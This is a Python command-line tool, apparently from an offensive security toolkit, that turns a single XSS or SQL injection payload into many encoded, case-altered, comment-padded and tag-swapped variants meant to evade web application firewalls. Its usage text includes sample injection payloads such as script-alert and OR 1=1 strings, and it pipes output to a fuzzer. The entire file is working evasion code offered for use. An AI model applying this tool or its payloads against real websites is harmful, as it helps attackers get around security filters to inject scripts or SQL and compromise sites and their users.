#!/usr/bin/env python3
"""
============================================================================
 mutate.py  --  Grammar/encoding mutation engine for WAF evasion.
============================================================================

WHY
    One payload that a WAF blocks becomes dozens of variants that might slip
    through. This takes a single payload and generates a deduplicated set of
    mutations: case tricks, comment insertion, encoding layers, whitespace and
    separator swaps, and tag/scheme variations — the manual tricks, automated.

USAGE
    python3 tools/payload-engine/mutate.py "<script>alert(1)</script>"
    python3 tools/payload-engine/mutate.py "' OR 1=1-- -" --class sqli --max 40
    # feed into a fuzzer:
    python3 tools/payload-engine/mutate.py "<svg onload=alert(1)>" | sort -u > xss-variants.txt

CLASSES
    auto (default) | xss | sqli | generic  — picks which mutation families apply.
"""
import argparse
import sys
import urllib.parse


# ---- individual mutators: each takes a str, returns a list of variants -----
def m_url(s):            return [urllib.parse.quote(s), urllib.parse.quote(urllib.parse.quote(s))]
def m_url_plus(s):       return [urllib.parse.quote_plus(s)]
def m_html_dec(s):       return ["".join(f"&#{ord(c)};" for c in s)]
def m_html_hex(s):       return ["".join(f"&#x{ord(c):x};" for c in s)]
def m_unicode(s):        return ["".join(f"\\u{ord(c):04x}" for c in s)]
def m_case(s):           return [s.swapcase(),
                                 "".join(c.upper() if i % 2 else c.lower() for i, c in enumerate(s))]
def m_nullbyte(s):       return [s + "%00", s.replace(" ", "%00", 1)] if " " in s else [s + "%00"]
def m_double_encode(s):  return [urllib.parse.quote(urllib.parse.quote(s, safe=""), safe="")]

# XSS-specific
def mx_tags(s):
    out = []
    if "<script>" in s.lower():
        inner = s[s.lower().find(">") + 1: s.lower().rfind("<")]
        out += [f"<svg/onload={inner.replace('alert','alert')}>",
                f"<img src=x onerror={inner}>",
                f"<iframe src=javascript:{inner}>",
                f"<body onload={inner}>"]
    return out
def mx_spacing(s):       return [s.replace(" ", "/**/"), s.replace(" ", "%09"),
                                 s.replace(" ", "%0a"), s.replace(">", "/>")]
def mx_mixed(s):         return [s.replace("script", "ScRiPt"),
                                 s.replace("onerror", "OnErRoR"),
                                 s.replace("alert", "al​ert")]  # zero-width

# SQLi-specific
def ms_comments(s):      return [s.replace(" ", "/**/"), s.replace("--", "#"),
                                 s.replace("OR", "/*!50000OR*/"),
                                 s.replace("=", "/**/=/**/")]
def ms_case(s):          return [s.upper(), s.lower(),
                                 s.replace("OR", "Or").replace("AND", "aNd")]
def ms_encode(s):        return [s.replace("'", "%27").replace(" ", "+"),
                                 s.replace("'", "\\'"), s.replace("=", "%3d")]


FAMILIES = {
    "generic": [m_url, m_url_plus, m_html_dec, m_html_hex, m_unicode, m_case,
                m_nullbyte, m_double_encode],
    "xss": [mx_tags, mx_spacing, mx_mixed, m_url, m_html_dec, m_html_hex, m_unicode],
    "sqli": [ms_comments, ms_case, ms_encode, m_url, m_case],
}


def detect(s):
    low = s.lower()
    if any(t in low for t in ("<script", "onerror", "onload", "<svg", "<img", "alert(")):
        return "xss"
    if any(t in low for t in ("' or", "union", "select", "--", "1=1", "sleep(")):
        return "sqli"
    return "generic"


def mutate(s, klass, limit):
    fams = FAMILIES["generic"][:]
    if klass in ("xss", "sqli"):
        fams = FAMILIES[klass]
    out = [s]
    for fn in fams:
        try:
            out += fn(s)
        except Exception:
            pass
    # dedupe preserving order; drop empties and exact original duplicates
    seen, uniq = set(), []
    for v in out:
        if v and v not in seen:
            seen.add(v)
            uniq.append(v)
    return uniq[:limit]


def main():
    ap = argparse.ArgumentParser(description="Mutate one payload into WAF-evasion variants.")
    ap.add_argument("payload", nargs="?", help="Payload (or read from stdin).")
    ap.add_argument("--class", dest="klass", default="auto",
                    choices=["auto", "xss", "sqli", "generic"])
    ap.add_argument("--max", type=int, default=50)
    args = ap.parse_args()

    payload = args.payload if args.payload is not None else sys.stdin.read().strip()
    if not payload:
        sys.exit("Give a payload (arg or stdin).")
    klass = detect(payload) if args.klass == "auto" else args.klass
    for v in mutate(payload, klass, args.max):
        print(v)


if __name__ == "__main__":
    main()
